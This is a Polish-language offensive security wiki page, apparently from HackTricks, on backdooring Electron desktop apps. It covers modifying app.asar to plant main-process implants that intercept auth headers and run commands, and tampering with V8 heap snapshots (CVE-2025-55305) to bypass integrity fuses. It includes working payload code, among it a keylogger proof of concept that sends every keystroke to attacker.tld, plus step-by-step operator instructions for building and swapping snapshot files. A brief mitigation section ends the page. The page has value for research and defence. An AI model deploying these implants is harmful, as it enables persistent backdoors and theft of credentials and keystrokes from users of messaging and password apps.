# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Wstrzykiwanie lokalnego kodu i manipulowanie migawkami w Electronie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokalne wstrzykiwanie kodu w Electronie

Jeśli możesz modyfikować lokalnie zainstalowaną aplikację Electron lub instrumentować jej działanie, możesz być w stanie sprawić, by wykonywała dowolny kod JavaScript. Zobacz:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Informacje o lokalnym inspektorze Node lub interfejsie debugowania Chromium DevTools znajdziesz w sekcji [Nadużywanie debugowania inspektora Node/CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Implanty w pliku ASAR/procesie głównym po uzyskaniu dostępu

Jeśli uzyskasz **dostęp do zapisu** do katalogu zasobów aplikacji Electron, bardzo praktyczną metodą działania po uzyskaniu dostępu jest **zmodyfikowanie `app.asar`** (lub ładowanego przez niego punktu wejścia JS) i poczekanie, aż użytkownik ponownie uruchomi aplikację. W przeciwieństwie do XSS ograniczonego do procesu renderera kod ładowany z **procesu głównego** jest wykonywany w **środowisku wykonawczym Node.js** aplikacji, dzięki czemu zazwyczaj może uzyskać dostęp do **systemu plików**, uruchamiać polecenia, przechwytywać wywołania API Electron oraz sprawdzać stan uwierzytelnionej aplikacji.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Typowy przebieg:

1. Rozpakuj `app.asar` i ustal właściwy plik startowy na podstawie `package.json` (`main`) lub istniejącej logiki uruchamiania.
2. Dodaj niewielki loader w **procesie głównym** (lub hook preload/procesu głównego) i ponownie spakuj archiwum.
3. Poczekaj, aż aplikacja zostanie ponownie uruchomiona, a następnie użyj implantu do przechwycenia danych z jej środowiska wykonawczego po odblokowaniu aplikacji desktopowej przez użytkownika lub jego uwierzytelnieniu.

Przykład minimalnej modyfikacji kodu startowego:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Praktyczne konsekwencje:

- **Kradzież danych z zaufanego klienta**: gdy aplikacja desktopowa odszyfruje lub wczyta dane użytkownika, implant może odczytać je ze środowiska wykonawczego. Dlatego **klienci komunikatorów z E2EE** (Signal/Slack/Mattermost) oraz **menedżery sejfów i sekretów** nadal są atrakcyjnymi celami na poziomie punktu końcowego.
- **Nadużywanie sesji/tokenów**: implanty Electron mogą wykraść pliki cookie aplikacji, tokeny typu bearer, nagłówki żądań, pliki obszaru roboczego lub dane uwierzytelniające repozytoriów udostępnione działającemu klientowi (na przykład uwierzytelnione rozszerzenia VS Code lub integracje z Git).
- **Wykorzystanie kontekstu ofiary**: zmodyfikowana aplikacja może pośredniczyć w żądaniach za pośrednictwem stacji roboczej ofiary, korzystając z jej adresu IP, odcisku TLS i sesji aplikacji, zamiast ograniczać się do eksfiltracji surowych tokenów.

> [!NOTE]
> Jeśli cel ma włączone **sprawdzanie integralności ASAR** / **OnlyLoadAppFromAsar** lub wzmocnione **bezpieczniki** Electron, może być potrzebna inna lokalna metoda ładowania kodu (na przykład nadużycie bezpieczników lub manipulowanie migawką). Więcej lokalnych opcji implantacji i szczegółów dotyczących bezpieczników opisano na stronie poświęconej wstrzykiwaniu kodu w systemie macOS.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Lokalne umieszczanie backdoora przez manipulowanie migawką sterty V8 (Electron/Chromium) – CVE-2025-55305

Aplikacje oparte na Electronie i Chromium podczas uruchamiania deserializują wstępnie zbudowaną migawkę sterty V8 (`v8_context_snapshot.bin`, a opcjonalnie także `browser_v8_context_snapshot.bin`) w celu zainicjowania każdego izolatu V8 (procesu głównego, preload i renderera). Historycznie bezpieczniki integralności Electron nie traktowały tych migawek jako wykonywalnej zawartości, dlatego nie obejmowały ich ani mechanizmy integralności oparte na bezpiecznikach, ani kontrole podpisu kodu systemu operacyjnego. W rezultacie zastąpienie migawki w instalacji z możliwością zapisu przez użytkownika pozwalało na ukryte i trwałe wykonywanie kodu w aplikacji bez modyfikowania podpisanych plików binarnych ani archiwum ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Najważniejsze informacje

- Luka w kontroli integralności: `EnableEmbeddedAsarIntegrityValidation` i `OnlyLoadAppFromAsar` sprawdzają JavaScript aplikacji wewnątrz archiwum ASAR, ale nie obejmowały migawek sterty V8 (CVE-2025-55305). Chromium również nie sprawdza integralności migawek.<sup>[[3]](#references)[[4]](#references)</sup>
- Warunki wstępne ataku: możliwość zapisu plików w katalogu instalacyjnym aplikacji. Jest to częste w systemach, w których aplikacje Electron lub przeglądarki Chromium są instalowane w ścieżkach zapisywalnych przez użytkownika (np. %AppData%\Local w systemie Windows; /Applications, z pewnymi zastrzeżeniami, w systemie macOS).
- Skutek: niezawodne wykonanie kodu JavaScript atakującego w dowolnym izolacie przez podmianę często używanej funkcji wbudowanej („gadżetu”), co umożliwia utrzymanie dostępu i uniknięcie weryfikacji podpisu kodu.
- Podatne środowiska: aplikacje Electron (nawet z włączonymi bezpiecznikami) oraz przeglądarki oparte na Chromium, które wczytują migawki z lokalizacji zapisywalnych przez użytkownika.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Generowanie złośliwej migawki bez kompilowania Chromium

- Użyj gotowego pakietu `electron-mksnapshot`, aby skompilować ładunek JS do migawki i zastąpić plik `v8_context_snapshot.bin` aplikacji.<sup>[[5]](#references)[[6]](#references)</sup>

Minimalny ładunek, który zgłasza wyjątek przy wywołaniu `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Kierowanie ładunku z uwzględnieniem izolatu (uruchamianie różnego kodu w procesie głównym i rendererze)

- Wykrywanie procesu głównego: w izolacie procesu głównego dostępne są globalne obiekty charakterystyczne dla Node.js, takie jak `process.pid`, `process.binding()` lub `process.dlopen`.
- Wykrywanie przeglądarki/renderera: w kontekście dokumentu dostępne są globalne obiekty charakterystyczne dla przeglądarki, takie jak `alert`.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Przykładowy gadżet, który jednokrotnie sprawdza możliwości Node.js w procesie głównym

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC kradzieży danych z kontekstu renderera/przeglądarki (np. Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Przebieg działania operatora

1) Utwórz plik `payload.js`, który podmienia często używaną funkcję wbudowaną (np. `Array.isArray`) i opcjonalnie rozgałęzia działanie w zależności od izolatu.
2) Skompiluj migawkę bez używania źródeł Chromium, korzystając z głównej wersji `electron-mksnapshot` zgodnej z główną wersją docelowego Electron:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Zastąp plik(i) migawki aplikacji docelowej, uwzględniając ustawienie bezpiecznika:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (używany w procesach innych niż główny oraz w procesie głównym, chyba że włączono bezpiecznik oddzielnej migawki przeglądarki)
   - `browser_v8_context_snapshot.bin` (używany w procesie głównym, gdy włączono `LoadBrowserProcessSpecificV8Snapshot`)
4) Uruchom aplikację; gadżet wykona się za każdym razem, gdy zostanie użyta wybrana funkcja wbudowana.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Uwagi i kwestie do rozważenia

- Obejście kontroli integralności/podpisu: pliki migawek nie są traktowane jako natywne pliki wykonywalne przez mechanizmy weryfikacji podpisu kodu i (historycznie) nie były objęte bezpiecznikami Electron ani mechanizmami kontroli integralności Chromium.
- Utrzymanie dostępu: zastąpienie migawki w instalacji zapisywalnej przez użytkownika zwykle przetrwa ponowne uruchomienie aplikacji i sprawia wrażenie, że aplikacja jest podpisana i legalna.
- Przeglądarki Chromium: ta sama metoda manipulacji dotyczy Chrome i jego pochodnych zainstalowanych w lokalizacjach zapisywalnych przez użytkownika. Chrome ma inne zabezpieczenia integralności, ale jawnie wyklucza ataki wymagające fizycznego dostępu lokalnego ze swojego modelu zagrożeń.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Wykrywanie i ograniczanie ryzyka

- Traktuj migawki jako zawartość wykonywalną i uwzględniaj je w egzekwowaniu integralności (poprawka CVE-2025-55305).
- Preferuj lokalizacje instalacji zapisywalne wyłącznie przez administratora; ustal wartości bazowe i monitoruj skróty dla `v8_context_snapshot.bin` oraz `browser_v8_context_snapshot.bin`.
- Wykrywaj zmiany wbudowanych funkcji na wczesnym etapie uruchamiania oraz nieoczekiwane zmiany migawek; generuj alerty, gdy zdeserializowane migawki nie odpowiadają oczekiwanym wartościom.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [JS-Tap v3: wykorzystanie JavaScriptowych implantów po przejęciu punktu końcowego](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Obejście kontroli integralności kodu w celu lokalnego zainstalowania backdoorów w Signal, 1Password, Slacku i innych aplikacjach](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Bezpieczniki Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Integralność ASAR w Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Niestandardowe migawki startowe V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: wyłącz ładowanie niepodpisanego kodu (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [FAQ dotyczące bezpieczeństwa Chrome: ataki wymagające fizycznego dostępu do urządzenia są poza zakresem](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
